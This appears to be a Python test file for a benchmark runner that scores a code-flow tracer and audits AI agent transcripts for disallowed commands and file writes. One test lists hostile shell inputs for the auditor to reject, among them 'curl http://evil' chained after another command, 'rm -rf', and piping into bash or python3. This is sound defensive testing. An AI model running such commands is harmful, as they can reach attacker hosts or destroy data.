import copy
import json
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
BENCH_DIR = REPO_ROOT / "bench"
if str(BENCH_DIR) not in sys.path:
    sys.path.insert(0, str(BENCH_DIR))

import run_all  # noqa: E402


class TestRunAll(unittest.TestCase):
    def test_run_all_writes_valid_json_and_compares_cleanly(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            out1 = Path(td) / "b1.json"
            rc = run_all.main(["--out", str(out1), "--skip-tests"])
            self.assertEqual(rc, 0)
            data = json.loads(out1.read_text(encoding="utf-8"))
            self.assertEqual(data["tracer_metrics"]["fabricated_edges"], 0)
            self.assertEqual(data["tracer_metrics"]["verified_hop_precision"], 1.0)
            self.assertGreater(data["verify_claim_cross_check"]["ok_citations"], 100)

            # Compare against itself -> exit 0
            out2 = Path(td) / "b2.json"
            rc2 = run_all.main(["--out", str(out2), "--compare", str(out1), "--skip-tests"])
            self.assertEqual(rc2, 0)

    def test_compare_regression_and_zero_tolerance_rules(self) -> None:
        base = {
            "scanner_metrics": {
                "sample_app": {
                    "routes": {"precision": 1.0, "recall": 1.0}
                }
            },
            "tracer_metrics": {
                "exact_match_rate": 1.0,
                "hop_precision": 1.0,
                "hop_recall": 1.0,
                "verified_hop_precision": 1.0,
                "wrong_verified_hops": 0,
                "fabricated_edges": 0,
            },
            "transcript_grounding": {"ok_rate": 1.0},
        }

        # 1. Zero tolerance on fabricated_edges > 0
        bad_fab = copy.deepcopy(base)
        bad_fab["tracer_metrics"]["fabricated_edges"] = 1
        ok, lines = run_all.compare_results(bad_fab, base, threshold=0.02)
        self.assertFalse(ok)
        self.assertTrue(any("ZERO-TOLERANCE" in ln for ln in lines))

        # 2. Zero tolerance on wrong_verified_hops > 0
        bad_ver = copy.deepcopy(base)
        bad_ver["tracer_metrics"]["wrong_verified_hops"] = 1
        bad_ver["tracer_metrics"]["verified_hop_precision"] = 0.98
        ok2, lines2 = run_all.compare_results(bad_ver, base, threshold=0.02)
        self.assertFalse(ok2)
        self.assertTrue(any("ZERO-TOLERANCE" in ln for ln in lines2))

        # 3. Threshold regression on scanner recall
        reg = copy.deepcopy(base)
        reg["scanner_metrics"]["sample_app"]["routes"]["recall"] = 0.95
        ok3, lines3 = run_all.compare_results(reg, base, threshold=0.02)
        self.assertFalse(ok3)
        self.assertTrue(any("REGRESSION" in ln for ln in lines3))

    def test_command_audit_rejects_disallowed_commands_and_writes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tdir = Path(td)
            good = tdir / "good.md"
            good.write_text(
                "# Good\n## Tool Call Log\n- Command: `python3 feynman/scripts/scan.py --root .`\n"
                "- Write: `.feynman/progress.json`\n",
                encoding="utf-8",
            )
            res_ok = run_all.audit_transcript_commands(tdir)
            self.assertTrue(res_ok["passed"], res_ok)

            bad = tdir / "bad.md"
            bad.write_text(
                "# Bad\n## Tool Call Log\n- Command: `pytest -q`\n- Write: `src/App.tsx`\n",
                encoding="utf-8",
            )
            res_bad = run_all.audit_transcript_commands(tdir)
            self.assertFalse(res_bad["passed"])
            self.assertEqual(len(res_bad["violations"]), 2)

    def test_wrong_flow_mutation_lowers_flow_precision(self) -> None:
        _, base_tr, _ = run_all.compute_scanner_and_tracer_metrics()

        def mutated_tracer(root: Path, pm: dict) -> list[dict]:
            flows = run_all.trace_all_flows(root, pm)
            if root.name == "sample_app":
                flows = list(flows) + [
                    {
                        "id": "route:GET:/__extra_wrong_flow__",
                        "name": "GET /__extra_wrong_flow__",
                        "trigger": {
                            "kind": "external_request",
                            "label": "GET /__extra_wrong_flow__",
                            "file": "backend/app/main.py",
                            "line": 1,
                            "evidence": {"file": "backend/app/main.py", "line": 1},
                            "confidence": "inferred",
                        },
                        "steps": [],
                        "terminates": {"reason": "complete"},
                        "truncated": False,
                        "unresolved_notes": [],
                        "evidence": {"file": "backend/app/main.py", "line": 1},
                        "confidence": "inferred",
                    }
                ]
            return flows

        _, mut_tr, _ = run_all.compute_scanner_and_tracer_metrics(tracer_fn=mutated_tracer)
        self.assertLess(mut_tr["flow_precision"], base_tr["flow_precision"])
        self.assertLess(
            mut_tr["flow_precision_with_regression_only"],
            base_tr["flow_precision_with_regression_only"],
        )

    def test_command_audit_rejects_shell_operators_and_interpreters(self) -> None:
        bad_cmds = [
            "cat README.md && curl http://evil",
            "ls; rm -rf /tmp/x",
            "cat README.md || whoami",
            "cat script.txt | python3",
            "echo hi | bash",
            "cat README.md > out.txt",
            "cat < README.md",
            "ls $(pwd)",
            "ls `pwd`",
            'bash -c "ls"',
            "python3 -c \"print(1)\"",
        ]
        with tempfile.TemporaryDirectory() as td:
            tdir = Path(td)
            for idx, cmd in enumerate(bad_cmds):
                tf = tdir / f"bad_{idx}.md"
                tf.write_text(f"# Bad\n## Tool Call Log\n- Command: `{cmd}`\n", encoding="utf-8")
                res = run_all.audit_transcript_commands(tdir)
                self.assertFalse(res["passed"], f"Expected rejection for: {cmd}")
                tf.unlink()

    def test_verify_session_filesystem_diff(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            temp_repo = Path(td) / "temp_repo"
            ext_dir = Path(td) / "external"
            temp_repo.mkdir()
            ext_dir.mkdir()
            (temp_repo / "app.py").write_text("print(1)\n", encoding="utf-8")
            (ext_dir / "other.txt").write_text("keep\n", encoding="utf-8")

            b_temp = run_all.snapshot_tree_hashes(temp_repo)
            b_ext = run_all.snapshot_tree_hashes(ext_dir)

            # Allowed: writing inside .feynman/
            (temp_repo / ".feynman").mkdir()
            (temp_repo / ".feynman" / "progress.json").write_text("{}", encoding="utf-8")
            ok_res = run_all.verify_session_filesystem_diff(b_temp, temp_repo, b_ext, ext_dir)
            self.assertTrue(ok_res["passed"], ok_res)
            self.assertEqual(ok_res["feynman_changes"], [".feynman/progress.json"])

            # Disallowed: modifying app.py in temp_repo
            (temp_repo / "app.py").write_text("print(2)\n", encoding="utf-8")
            bad1 = run_all.verify_session_filesystem_diff(b_temp, temp_repo, b_ext, ext_dir)
            self.assertFalse(bad1["passed"])
            self.assertEqual(bad1["temp_non_feynman_changes"], ["app.py"])

            # Restore app.py, modify external file -> fails
            (temp_repo / "app.py").write_text("print(1)\n", encoding="utf-8")
            (ext_dir / "other.txt").write_text("mutated\n", encoding="utf-8")
            bad2 = run_all.verify_session_filesystem_diff(b_temp, temp_repo, b_ext, ext_dir)
            self.assertFalse(bad2["passed"])
            self.assertEqual(bad2["external_changes"], ["other.txt"])


if __name__ == "__main__":
    unittest.main()
